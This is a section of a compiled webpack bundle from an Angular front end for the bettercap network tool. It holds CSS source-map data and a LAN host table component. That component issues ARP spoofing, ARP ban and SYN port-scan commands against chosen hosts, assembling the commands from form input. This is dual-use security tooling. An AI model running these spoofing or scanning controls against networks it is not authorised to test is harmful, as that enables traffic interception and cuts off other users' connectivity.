24gdWwgbGkge1xyXG4gIHBhZGRpbmc6IDVweDtcclxuICBjdXJzb3I6IHBvaW50ZXI7XHJcbn1cclxuXHJcbmRpdi5tZW51LWRyb3Bkb3duIHVsIGxpOmhvdmVyIHtcclxuICBiYWNrZ3JvdW5kLWNvbG9yOiAjNDE0NTQ5O1xyXG59XHJcblxyXG5kaXYubWVudS1kcm9wZG93biB1bCBsaSBhIHtcclxuICBjb2xvcjogd2hpdGUgIWltcG9ydGFudDtcclxuICB3aWR0aDogMTAwJSAhaW1wb3J0YW50O1xyXG4gIGRpc3BsYXk6IGJsb2NrO1xyXG4gIGN1cnNvcjogcG9pbnRlcjtcclxufVxyXG5cclxuZGl2Lm1lbnUtZHJvcGRvd24gdWwgbGkgYTpob3ZlciB7XHJcbiAgdGV4dC1kZWNvcmF0aW9uOiBub25lO1xyXG59XHJcblxyXG4uZHJvcC1sZWZ0IHtcclxuICByaWdodDogYXV0bztcclxuICBsZWZ0OiAwO1xyXG59XHJcblxyXG50ci5hbGl2ZSB7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcclxufVxyXG5cclxudHIuYWxpdmUgdGQudGltZSB7XHJcbiAgZm9udC13ZWlnaHQ6IGJvbGQ7XHJcbn1cclxuXHJcbnRkLm5vd3JhcCxcclxudGgubm93cmFwLFxyXG50ci5ub3dyYXAge1xyXG4gIHdoaXRlLXNwYWNlOiBub3dyYXA7XHJcbn1cclxuXHJcbnRhYmxlLnRhYmxlLWRhcmsgdGJvZHkgdHI6aG92ZXIge1xyXG4gIGJhY2tncm91bmQtY29sb3I6IHJnYmEoMzgsIDQ1LCA1MywgMC45NSk7XHJcbn1cclxuXHJcbnRkLm1ldGFzIC5iYWRnZSB7XHJcbiAgbWFyZ2luLWxlZnQ6IDVweDtcclxufVxyXG4vKiMgc291cmNlTWFwcGluZ1VSTD1kYXRhOmFwcGxpY2F0aW9uL2pzb247YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk5VmMyVnljeTlsZG1sc2MyOWphMlYwTDBKaGFHRnRkWFF2VEdGaUwySmxkSFJsY21OaGNDOTFhUzl6Y21NdllYQndMMk52YlhCdmJtVnVkSE12YkdGdUxYUmhZbXhsTDJ4aGJpMTBZV0pzWlM1amIyMXdiMjVsYm5RdWMyTnpjeUlzSW5OeVl5OWhjSEF2WTI5dGNHOXVaVzUwY3k5c1lXNHRkR0ZpYkdVdmJHRnVMWFJoWW14bExtTnZiWEJ2Ym1WdWRDNXpZM056SWl3aUwxVnpaWEp6TDJWMmFXeHpiMk5yWlhRdlFtRm9ZVzExZEM5TVlXSXZZbVYwZEdWeVkyRndMM1ZwTDNOMFpHbHVJbDBzSW01aGJXVnpJanBiWFN3aWJXRndjR2x1WjNNaU9pSkJRVUZCTzBWQlEwa3NhME5CUVVFN1JVRkRRU3huUWtGQlFUdEZRVU5CTEdkQ1FVRkJPMFZCUTBFc2EwSkJRVUU3UlVGRFFTeG5Ra0ZCUVR0RlFVTkJMRkZCUVVFN1JVRkRRU3hUUVVGQk8wVkJRMEVzZDBOQlFVRTdWVUZCUVN4blEwRkJRVHRGUVVOQkxHRkJRVUU3UlVGRFFTeFpRVUZCTzBWQlEwRXNZVUZCUVR0RlFVTkJMRzlDUVVGQk8wRkRRMG83TzBGRVJVRTdSVUZEU1N4cFFrRkJRVHRGUVVOQkxHbENRVUZCTzBGRFEwbzdPMEZFUlVFN1JVRkRTU3g1UWtGQlFUdEJRME5LT3p0QlJFVkJPMFZCUTBrc1lVRkJRVHRGUVVOQkxHdENRVUZCTzBWQlEwRXNVVUZCUVR0RlFVTkJMRmxCUVVFN1JVRkRRU3g1UWtGQlFUdEZRVU5CTEd0Q1FVRkJPMFZCUTBFc2VVSkJRVUU3UlVGRFFTeGpRVUZCTzBWQlEwRXNhVUpCUVVFN1FVTkRTanM3UVVSRlFUdEZRVU5KTEdOQlFVRTdSVUZEUVN4WlFVRkJPMFZCUTBFc2VVSkJRVUU3UlVGRFFTeHJRa0ZCUVR0RlFVTkJMSGxDUVVGQk8wVkJRMEVzYVVKQlFVRTdRVU5EU2pzN1FVUkZVVHRGUVVOSkxGbEJRVUU3UlVGRFFTeGxRVUZCTzBGRFFWbzdPMEZFUTFrN1JVRkRTU3g1UWtGQlFUdEJRME5vUWpzN1FVUkRXVHRGUVVOSkxIVkNRVUZCTzBWQlEwRXNjMEpCUVVFN1JVRkRRU3hqUVVGQk8wVkJRMEVzWlVGQlFUdEJRME5vUWpzN1FVUkJaMEk3UlVGRFNTeHhRa0ZCUVR0QlEwVndRanM3UVVSTFFUdEZRVU5KTEZkQlFVRTdSVUZEUVN4UFFVRkJPMEZEUmtvN08wRkVTMEU3UlVGRFNTeDVRa0ZCUVR0QlEwWktPenRCUkVkSk8wVkJRMGtzYVVKQlFVRTdRVU5FVWpzN1FVUkxRVHM3TzBWQlIwa3NiVUpCUVVFN1FVTkdTanM3UVVSUFVUdEZRVU5KTEhkRFFVRkJPMEZEU2xvN08wRkRPVVZKTzBWQlEwa3NaMEpCUVVFN1FVUnBSbElpTENKbWFXeGxJam9pYzNKakwyRndjQzlqYjIxd2IyNWxiblJ6TDJ4aGJpMTBZV0pzWlM5c1lXNHRkR0ZpYkdVdVkyOXRjRzl1Wlc1MExuTmpjM01pTENKemIzVnlZMlZ6UTI5dWRHVnVkQ0k2V3lJdWNHRjFjMlZrT21GbWRHVnlJSHRjYmlBZ0lDQm1iMjUwTFdaaGJXbHNlVG9nSjBadmJuUWdRWGRsYzI5dFpTQTFJRVp5WldVbk8xeHVJQ0FnSUdadmJuUXRkMlZwWjJoME9pQTVNREE3WEc0Z0lDQWdZMjl1ZEdWdWREb2dYQ0pjWEdZd05HTmNJanNnWEc0Z0lDQWdjRzl6YVhScGIyNDZJR0ZpYzI5c2RYUmxPMXh1SUNBZ0lHWnZiblF0YzJsNlpUb2dOREF3Y0hnN1hHNGdJQ0FnZEc5d09pQTFNQ1U3WEc0Z0lDQWdiR1ZtZERvZ05UQWxPMXh1SUNBZ0lIUnlZVzV6Wm05eWJUb2dkSEpoYm5Oc1lYUmxLQzAxTUNVc0lDMDFNQ1VwTzF4dUlDQWdJRzl3WVdOcGRIazZJQzR3TWp0Y2JpQWdJQ0JqYjJ4dmNqb2dkMmhwZEdVN1hHNGdJQ0FnZWkxcGJtUmxlRG9nTVRBd01EdGNiaUFnSUNCd2IybHVkR1Z5TFdWMlpXNTBjem9nYm05dVpUdGNibjFjYmx4dVpHbDJMblJoWW14bExYSmxjM0J2Ym5OcGRtVWdlMXh1SUNBZ0lHMXBiaTFvWldsbmFIUTZJRFl3TUhCNE8xeHVJQ0FnSUc5MlpYSm1iRzkzT2lCcGJtbDBhV0ZzTzF4dWZWeHVYRzR1ZEdGaWJHVWdMblJoWW14bElIdGNiaUFnSUNCaVlXTnJaM0p2ZFc1a0xXTnZiRzl5T2lBak16RXpOVE01TzF4dWZWeHVYRzVrYVhZdWRHRmliR1V0WkhKdmNHUnZkMjRnZTF4dUlDQWdJSG90YVc1a1pYZzZJREV3TURBN1hHNGdJQ0FnY0c5emFYUnBiMjQ2SUdGaWMyOXNkWFJsTzF4dUlDQWdJSEpwWjJoME9pQXdPMXh1SUNBZ0lIQmhaR1JwYm1jNklEVndlRHRjYmlBZ0lDQmliM0prWlhJNklERndlQ0J6YjJ4cFpDQWpNakV5TlRJNU8xeHVJQ0FnSUdKdmNtUmxjaTF5WVdScGRYTTZJRE53ZUR0Y2JpQWdJQ0JpWVdOclozSnZkVzVrTFdOdmJHOXlPaUFqTXpFek5UTTVPMXh1SUNBZ0lHUnBjM0JzWVhrNklIUmhZbXhsTzF4dUlDQWdJR1p2Ym5RdGMybDZaVG9nTGpoeVpXMDdYRzU5WEc1Y2JtUnBkaTV0Wlc1MUxXUnliM0JrYjNkdUlIdGNiaUFnSUNCNkxXbHVaR1Y0T2lBNU9UazVPVHRjYmlBZ0lDQndZV1JrYVc1bk9pQTFjSGc3WEc0Z0lDQWdZbTl5WkdWeU9pQXhjSGdnYzI5c2FXUWdJekl4TWpVeU9UdGNiaUFnSUNCaWIzSmtaWEl0Y21Ga2FYVnpPaUF6Y0hnN1hHNGdJQ0FnWW1GamEyZHliM1Z1WkMxamIyeHZjam9nSXpNeE16VXpPVHRjYmlBZ0lDQm1iMjUwTFhOcGVtVTZJQzQ0Y21WdE8xeHVYRzRnSUNBZ2RXd2dlMXh1SUNBZ0lDQWdJQ0JzYVNCN1hHNGdJQ0FnSUNBZ0lDQWdJQ0J3WVdSa2FXNW5PaUExY0hnN1hHNGdJQ0FnSUNBZ0lDQWdJQ0JqZFhKemIzSTZJSEJ2YVc1MFpYSTdYRzRnSUNBZ0lDQWdJQ0FnSUNBbU9taHZkbVZ5SUh0Y2JpQWdJQ0FnSUNBZ0lDQWdJQ0FnSUNCaVlXTnJaM0p2ZFc1a0xXTnZiRzl5T2lBak5ERTBOVFE1TzF4dUlDQWdJQ0FnSUNBZ0lDQWdmVnh1SUNBZ0lDQWdJQ0FnSUNBZ1lTQjdYRzRnSUNBZ0lDQWdJQ0FnSUNBZ0lDQWdZMjlzYjNJNklIZG9hWFJsSUNGcGJYQnZjblJoYm5RN1hHNGdJQ0FnSUNBZ0lDQWdJQ0FnSUNBZ2QybGtkR2c2SURFd01DVWdJV2x0Y0c5eWRHRnVkRHRjYmlBZ0lDQWdJQ0FnSUNBZ0lDQWdJQ0JrYVhOd2JHRjVPaUJpYkc5amF6dGNiaUFnSUNBZ0lDQWdJQ0FnSUNBZ0lDQmpkWEp6YjNJNklIQnZhVzUwWlhJN1hHNGdJQ0FnSUNBZ0lDQWdJQ0FnSUNBZ0pqcG9iM1psY2lCN1hHNGdJQ0FnSUNBZ0lDQWdJQ0FnSUNBZ0lDQWdJSFJsZUhRdFpHVmpiM0poZEdsdmJqb2dibTl1WlR0Y2JpQWdJQ0FnSUNBZ0lDQWdJQ0FnSUNCOVhHNGdJQ0FnSUNBZ0lDQWdJQ0I5WEc0Z0lDQWdJQ0FnSUgxY2JpQWdJQ0I5WEc1OVhHNWNiaTVrY205d0xXeGxablFnZTF4dUlDQWdJSEpwWjJoME9pQmhkWFJ2TzF4dUlDQWdJR3hsWm5RNklEQTdYRzU5WEc1Y2JuUnlMbUZzYVhabElIdGNiaUFnSUNCaVlXTnJaM0p2ZFc1a0xXTnZiRzl5T2lBak16RXpOVE01TzF4dUlDQWdJSFJrTG5ScGJXVWdlMXh1SUNBZ0lDQWdJQ0JtYjI1MExYZGxhV2RvZERvZ1ltOXNaRHNnWEc0Z0lDQWdmVnh1ZlZ4dVhHNTBaQzV1YjNkeVlYQXNYRzUwYUM1dWIzZHlZWEFzWEc1MGNpNXViM2R5WVhBZ2UxeHVJQ0FnSUhkb2FYUmxMWE53WVdObE9pQnViM2R5WVhBN1hHNTlYRzVjYm5SaFlteGxMblJoWW14bExXUmhjbXNnZTF4dUlDQWdJSFJpYjJSNUlIdGNiaUFnSUNBZ0lDQWdkSEk2YUc5MlpYSWdlMXh1SUNBZ0lDQWdJQ0FnSUNBZ1ltRmphMmR5YjNWdVpDMWpiMnh2Y2pvZ2NtZGlZU2d6T0N3Z05EVXNJRFV6TENBd0xqazFLVHRjYmlBZ0lDQWdJQ0FnZlZ4dUlDQWdJSDFjYm4xY2JpSXNJaTV3WVhWelpXUTZZV1owWlhJZ2UxeHVJQ0JtYjI1MExXWmhiV2xzZVRvZ1hDSkdiMjUwSUVGM1pYTnZiV1VnTlNCR2NtVmxYQ0k3WEc0Z0lHWnZiblF0ZDJWcFoyaDBPaUE1TURBN1hHNGdJR052Ym5SbGJuUTZJRndpWEZ4bU1EUmpYQ0k3WEc0Z0lIQnZjMmwwYVc5dU9pQmhZbk52YkhWMFpUdGNiaUFnWm05dWRDMXphWHBsT2lBME1EQndlRHRjYmlBZ2RHOXdPaUExTUNVN1hHNGdJR3hsWm5RNklEVXdKVHRjYmlBZ2RISmhibk5tYjNKdE9pQjBjbUZ1YzJ4aGRHVW9MVFV3SlN3Z0xUVXdKU2s3WEc0Z0lHOXdZV05wZEhrNklEQXVNREk3WEc0Z0lHTnZiRzl5T2lCM2FHbDBaVHRjYmlBZ2VpMXBibVJsZURvZ01UQXdNRHRjYmlBZ2NHOXBiblJsY2kxbGRtVnVkSE02SUc1dmJtVTdYRzU5WEc1Y2JtUnBkaTUwWVdKc1pTMXlaWE53YjI1emFYWmxJSHRjYmlBZ2JXbHVMV2hsYVdkb2REb2dOakF3Y0hnN1hHNGdJRzkyWlhKbWJHOTNPaUJwYm1sMGFXRnNPMXh1ZlZ4dVhHNHVkR0ZpYkdVZ0xuUmhZbXhsSUh0Y2JpQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dJek14TXpVek9UdGNibjFjYmx4dVpHbDJMblJoWW14bExXUnliM0JrYjNkdUlIdGNiaUFnZWkxcGJtUmxlRG9nTVRBd01EdGNiaUFnY0c5emFYUnBiMjQ2SUdGaWMyOXNkWFJsTzF4dUlDQnlhV2RvZERvZ01EdGNiaUFnY0dGa1pHbHVaem9nTlhCNE8xeHVJQ0JpYjNKa1pYSTZJREZ3ZUNCemIyeHBaQ0FqTWpFeU5USTVPMXh1SUNCaWIzSmtaWEl0Y21Ga2FYVnpPaUF6Y0hnN1hHNGdJR0poWTJ0bmNtOTFibVF0WTI5c2IzSTZJQ016TVRNMU16azdYRzRnSUdScGMzQnNZWGs2SUhSaFlteGxPMXh1SUNCbWIyNTBMWE5wZW1VNklEQXVPSEpsYlR0Y2JuMWNibHh1WkdsMkxtMWxiblV0WkhKdmNHUnZkMjRnZTF4dUlDQjZMV2x1WkdWNE9pQTVPVGs1T1R0Y2JpQWdjR0ZrWkdsdVp6b2dOWEI0TzF4dUlDQmliM0prWlhJNklERndlQ0J6YjJ4cFpDQWpNakV5TlRJNU8xeHVJQ0JpYjNKa1pYSXRjbUZrYVhWek9pQXpjSGc3WEc0Z0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNklDTXpNVE0xTXprN1hHNGdJR1p2Ym5RdGMybDZaVG9nTUM0NGNtVnRPMXh1ZlZ4dVpHbDJMbTFsYm5VdFpISnZjR1J2ZDI0Z2RXd2diR2tnZTF4dUlDQndZV1JrYVc1bk9pQTFjSGc3WEc0Z0lHTjFjbk52Y2pvZ2NHOXBiblJsY2p0Y2JuMWNibVJwZGk1dFpXNTFMV1J5YjNCa2IzZHVJSFZzSUd4cE9taHZkbVZ5SUh0Y2JpQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dJelF4TkRVME9UdGNibjFjYm1ScGRpNXRaVzUxTFdSeWIzQmtiM2R1SUhWc0lHeHBJR0VnZTF4dUlDQmpiMnh2Y2pvZ2QyaHBkR1VnSVdsdGNHOXlkR0Z1ZER0Y2JpQWdkMmxrZEdnNklERXdNQ1VnSVdsdGNHOXlkR0Z1ZER0Y2JpQWdaR2x6Y0d4aGVUb2dZbXh2WTJzN1hHNGdJR04xY25OdmNqb2djRzlwYm5SbGNqdGNibjFjYm1ScGRpNXRaVzUxTFdSeWIzQmtiM2R1SUhWc0lHeHBJR0U2YUc5MlpYSWdlMXh1SUNCMFpYaDBMV1JsWTI5eVlYUnBiMjQ2SUc1dmJtVTdYRzU5WEc1Y2JpNWtjbTl3TFd4bFpuUWdlMXh1SUNCeWFXZG9kRG9nWVhWMGJ6dGNiaUFnYkdWbWREb2dNRHRjYm4xY2JseHVkSEl1WVd4cGRtVWdlMXh1SUNCaVlXTnJaM0p2ZFc1a0xXTnZiRzl5T2lBak16RXpOVE01TzF4dWZWeHVkSEl1WVd4cGRtVWdkR1F1ZEdsdFpTQjdYRzRnSUdadmJuUXRkMlZwWjJoME9pQmliMnhrTzF4dWZWeHVYRzUwWkM1dWIzZHlZWEFzWEc1MGFDNXViM2R5WVhBc1hHNTBjaTV1YjNkeVlYQWdlMXh1SUNCM2FHbDBaUzF6Y0dGalpUb2dibTkzY21Gd08xeHVmVnh1WEc1MFlXSnNaUzUwWVdKc1pTMWtZWEpySUhSaWIyUjVJSFJ5T21odmRtVnlJSHRjYmlBZ1ltRmphMmR5YjNWdVpDMWpiMnh2Y2pvZ2NtZGlZU2d6T0N3Z05EVXNJRFV6TENBd0xqazFLVHRjYm4xY2JseHVkR1F1YldWMFlYTWdMbUpoWkdkbElIdGNiaUFnYldGeVoybHVMV3hsWm5RNklEVndlRHRjYm4waUxDSkFhVzF3YjNKMElGd2lkR0ZpYkdWelhDSTdYRzVjYm5Sa0xtMWxkR0Z6SUh0Y2JpQWdJQ0F1WW1Ga1oyVWdlMXh1SUNBZ0lDQWdJQ0J0WVhKbmFXNHRiR1ZtZERvZ05YQjRPMXh1SUNBZ0lIMWNibjFjYmlKZGZRPT0gKi8iLCIucGF1c2VkOmFmdGVyIHtcbiAgZm9udC1mYW1pbHk6IFwiRm9udCBBd2Vzb21lIDUgRnJlZVwiO1xuICBmb250LXdlaWdodDogOTAwO1xuICBjb250ZW50OiBcIlxcZjA0Y1wiO1xuICBwb3NpdGlvbjogYWJzb2x1dGU7XG4gIGZvbnQtc2l6ZTogNDAwcHg7XG4gIHRvcDogNTAlO1xuICBsZWZ0OiA1MCU7XG4gIC13ZWJraXQtdHJhbnNmb3JtOiB0cmFuc2xhdGUoLTUwJSwgLTUwJSk7XG4gIHRyYW5zZm9ybTogdHJhbnNsYXRlKC01MCUsIC01MCUpO1xuICBvcGFjaXR5OiAwLjAyO1xuICBjb2xvcjogd2hpdGU7XG4gIHotaW5kZXg6IDEwMDA7XG4gIHBvaW50ZXItZXZlbnRzOiBub25lO1xufVxuXG5kaXYudGFibGUtcmVzcG9uc2l2ZSB7XG4gIG1pbi1oZWlnaHQ6IDYwMHB4O1xuICBvdmVyZmxvdzogaW5pdGlhbDtcbn1cblxuLnRhYmxlIC50YWJsZSB7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMTM1Mzk7XG59XG5cbmRpdi50YWJsZS1kcm9wZG93biB7XG4gIHotaW5kZXg6IDEwMDA7XG4gIHBvc2l0aW9uOiBhYnNvbHV0ZTtcbiAgcmlnaHQ6IDA7XG4gIHBhZGRpbmc6IDVweDtcbiAgYm9yZGVyOiAxcHggc29saWQgIzIxMjUyOTtcbiAgYm9yZGVyLXJhZGl1czogM3B4O1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzEzNTM5O1xuICBkaXNwbGF5OiB0YWJsZTtcbiAgZm9udC1zaXplOiAwLjhyZW07XG59XG5cbmRpdi5tZW51LWRyb3Bkb3duIHtcbiAgei1pbmRleDogOTk5OTk7XG4gIHBhZGRpbmc6IDVweDtcbiAgYm9yZGVyOiAxcHggc29saWQgIzIxMjUyOTtcbiAgYm9yZGVyLXJhZGl1czogM3B4O1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzEzNTM5O1xuICBmb250LXNpemU6IDAuOHJlbTtcbn1cblxuZGl2Lm1lbnUtZHJvcGRvd24gdWwgbGkge1xuICBwYWRkaW5nOiA1cHg7XG4gIGN1cnNvcjogcG9pbnRlcjtcbn1cblxuZGl2Lm1lbnUtZHJvcGRvd24gdWwgbGk6aG92ZXIge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjNDE0NTQ5O1xufVxuXG5kaXYubWVudS1kcm9wZG93biB1bCBsaSBhIHtcbiAgY29sb3I6IHdoaXRlICFpbXBvcnRhbnQ7XG4gIHdpZHRoOiAxMDAlICFpbXBvcnRhbnQ7XG4gIGRpc3BsYXk6IGJsb2NrO1xuICBjdXJzb3I6IHBvaW50ZXI7XG59XG5cbmRpdi5tZW51LWRyb3Bkb3duIHVsIGxpIGE6aG92ZXIge1xuICB0ZXh0LWRlY29yYXRpb246IG5vbmU7XG59XG5cbi5kcm9wLWxlZnQge1xuICByaWdodDogYXV0bztcbiAgbGVmdDogMDtcbn1cblxudHIuYWxpdmUge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzEzNTM5O1xufVxuXG50ci5hbGl2ZSB0ZC50aW1lIHtcbiAgZm9udC13ZWlnaHQ6IGJvbGQ7XG59XG5cbnRkLm5vd3JhcCxcbnRoLm5vd3JhcCxcbnRyLm5vd3JhcCB7XG4gIHdoaXRlLXNwYWNlOiBub3dyYXA7XG59XG5cbnRhYmxlLnRhYmxlLWRhcmsgdGJvZHkgdHI6aG92ZXIge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiByZ2JhKDM4LCA0NSwgNTMsIDAuOTUpO1xufVxuXG50ZC5tZXRhcyAuYmFkZ2Uge1xuICBtYXJnaW4tbGVmdDogNXB4O1xufVxuXG4iXX0= */"

/***/ }),

/***/ "./src/app/components/lan-table/lan-table.component.ts":
/*!*************************************************************!*\
  !*** ./src/app/components/lan-table/lan-table.component.ts ***!
  \*************************************************************/
/*! exports provided: LanTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "LanTableComponent", function() { return LanTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var LanTableComponent = /** @class */ (function () {
    function LanTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.hosts = [];
        this.isSpoofing = false;
        this.viewSpoof = false;
        this.spoofList = {};
        this.spoofOpts = {
            targets: '',
            whitelist: '',
            fullduplex: false,
            internal: false,
            ban: false
        };
        this.scanState = {
            scanning: [],
            progress: 0.0
        };
        this.visibleMeta = null;
        this.visibleMenu = null;
        this.sort = { field: 'ipv4', type: 'ip', direction: 'desc' };
        this.update(this.api.session);
    }
    LanTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.hosts, event);
        });
    };
    LanTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    LanTableComponent.prototype.isSpoofed = function (host) {
        return (host.ipv4 in this.spoofList);
    };
    LanTableComponent.prototype.updateSpoofOpts = function () {
        this.spoofOpts.targets = Object.keys(this.spoofList).join(', ');
    };
    LanTableComponent.prototype.resetSpoofOpts = function () {
        this.spoofOpts = {
            targets: this.api.session.env.data['arp.spoof.targets'],
            whitelist: this.api.session.env.data['arp.spoof.whitelist'],
            fullduplex: this.api.session.env.data['arp.spoof.fullduplex'].toLowerCase() == 'true',
            internal: this.api.session.env.data['arp.spoof.internal'].toLowerCase() == 'true',
            ban: false
        };
    };
    LanTableComponent.prototype.hideSpoofMenu = function () {
        this.viewSpoof = false;
        this.resetSpoofOpts();
    };
    LanTableComponent.prototype.showSpoofMenuFor = function (host, add) {
        if (add)
            this.spoofList[host.ipv4] = true;
        else
            delete this.spoofList[host.ipv4];
        this.updateSpoofOpts();
        this.visibleMenu = null;
        this.viewSpoof = true;
    };
    LanTableComponent.prototype.updateSpoofingList = function () {
        var newSpoofList = this.spoofList;
        $('.spoof-toggle').each(function (i, toggle) {
            var $toggle = $(toggle);
            var ip = $toggle.attr('data-ip');
            if ($toggle.is(':checked')) {
                newSpoofList[ip] = true;
            }
            else {
                delete newSpoofList[ip];
            }
        });
        this.spoofList = newSpoofList;
        this.updateSpoofOpts();
    };
    LanTableComponent.prototype.onSpoofStart = function () {
        if (this.isSpoofing && !confirm("This will unspoof the current targets, set the new parameters and restart the module. Continue?"))
            return;
        this.api.cmd('set arp.spoof.targets ' + (this.spoofOpts.targets == "" ? '""' : this.spoofOpts.targets));
        this.api.cmd('set arp.spoof.whitelist ' + (this.spoofOpts.whitelist == "" ? '""' : this.spoofOpts.whitelist));
        this.api.cmd('set arp.spoof.fullduplex ' + this.spoofOpts.fullduplex);
        this.api.cmd('set arp.spoof.internal ' + this.spoofOpts.internal);
        var onCmd = this.spoofOpts.ban ? 'arp.ban on' : 'arp.spoof on';
        if (this.isSpoofing) {
            this.api.cmd('arp.spoof off; ' + onCmd);
        }
        else {
            this.api.cmd(onCmd);
        }
        this.viewSpoof = false;
        this.resetSpoofOpts();
    };
    LanTableComponent.prototype.update = function (session) {
        var ipRe = /^(?=.*[^\.]$)((25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.?){4}$/;
        var spoofing = this.api.session.env.data['arp.spoof.targets']
            // split by comma and trim spaces
            .split(',')
            .map(function (s) { return s.trim(); })
            // remove empty elements
            .filter(function (s) { return s.length; });
        this.isSpoofing = this.api.module('arp.spoof').running;
        this.scanState = this.api.module('syn.scan').state;
        // freeze the interface while the user is doing something
        if (this.viewSpoof || $('.menu-dropdown').is(':visible'))
            return;
        this.resetSpoofOpts();
        this.spoofList = {};
        // if there are elements that are not IP addresses, it means the user
        // has set the variable manually, which overrides the UI spoof list.
        for (var i_1 = 0; i_1 < spoofing.length; i_1++) {
            if (ipRe.test(spoofing[i_1])) {
                this.spoofList[spoofing[i_1]] = true;
            }
            else {
                this.spoofList = {};
                break;
            }
        }
        this.iface = session.interface;
        this.gateway = session.gateway;
        this.hosts = [];
        // if we `this.hosts` = session.lan['hosts'], pushing
        // to this.hosts will also push to the session object
        // duplicating the iface and gateway.
        for (var i = 0; i < session.lan['hosts'].length; i++) {
            var host = session.lan['hosts'][i];
            // get traffic details for this host
            var sent = 0, received = 0;
            if (host.ipv4 in session.packets.traffic) {
                var traffic = session.packets.traffic[host.ipv4];
                sent = traffic.sent;
                received = traffic.received;
            }
            host.sent = sent;
            host.received = received;
            this.hosts.push(host);
        }
        if (this.iface.mac == this.gateway.mac) {
            this.hosts.push(this.iface);
        }
        else {
            this.hosts.push(this.iface);
            this.hosts.push(this.gateway);
        }
        this.sortService.sort(this.hosts, this.sort);
    };
    LanTableComponent.prototype.setAlias = function (host) {
        $('#in').val(host.alias);
        $('#inhost').val(host.mac);
        $('#inputModalTitle').html('Set alias for ' + host.mac);
        $('#inputModal').modal('show');
    };
    LanTableComponent.prototype.doSetAlias = function () {
        $('#inputModal').modal('hide');
        var mac = $('#inhost').val();
        var alias = $('#in').val();
        if (alias.trim() == "")
            alias = '""';
        this.api.cmd("alias " + mac + " " + alias);
    };
    LanTableComponent.prototype.showScannerModal = function (host) {
        $('#scanIP').val(host.ipv4);
        $('#startPort').val('1');
        $('#endPort').val('10000');
        $('#scannerModal').modal('show');
    };
    LanTableComponent.prototype.doPortScan = function () {
        var ip = $('#scanIP').val();
        var startPort = $('#startPort').val();
        var endPort = $('#endPort').val();
        $('#scannerModal').modal('hide');
        this.api.cmd("syn.scan " + ip + " " + startPort + " " + endPort);
    };
    LanTableComponent.prototype.groupMetas = function (metas) {
        var grouped = {};
        for (var name_1 in metas) {
            var parts = name_1.split(':'), group = parts[0].toUpperCase(), sub = parts[1];
            if (group in grouped) {
                grouped[group][sub] = metas[name_1];
            }
            else {
                grouped[group] = {};
                grouped[group][sub] = metas[name_1];
            }
        }
        // console.log("grouped", grouped);
        return grouped;
    };
    LanTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-lan-table',
            template: __webpack_require__(/*! ./lan-table.component.html */ "./src/app/components/lan-table/lan-table.component.html"),
            styles: [__webpack_require__(/*! ./lan-table.component.scss */ "./src/app/components/lan-table/lan-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__["ClipboardService"]])
    ], LanTableComponent);
    return LanTableComponent;
}());



/***/ }),

/***/ "./src/app/components/login/login.component.html":
/*!*******************************************************!*\
  !*** ./src/app/components/login/login.component.html ***!
  \*******************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<form [formGroup]=\"loginForm\" (ngSubmit)=\"onSubmit()\" class=\"form-signin shadow-lg p-3 mb-5 bg-white rounded\">\r\n<img [src]=\"'./assets/images/logo.png'\" width=\"150px\" alt=\"WiseWater - Logo\" class=\"img-responsive\">\n  <div style=\"text-align: center; margin-top: 15px\">\r\n<small>WiseWater {{ env.name }} v{{ env.version }} | compatible with bettercap v{{ env.requires }}</small>\n  </div>\r\n\r\n  <hr/>\r\n\r\n  <ngb-alert *ngIf=\"error && error.status == 401 && submitted\" type=\"danger\" (close)=\"error = submitted = false\">\r\n    {{error.status}} {{error.statusText}}: wrong credentials.\r\n  </ngb-alert>\r\n  <ngb-alert *ngIf=\"error && error.status == 666 && submitted\" type=\"danger\" 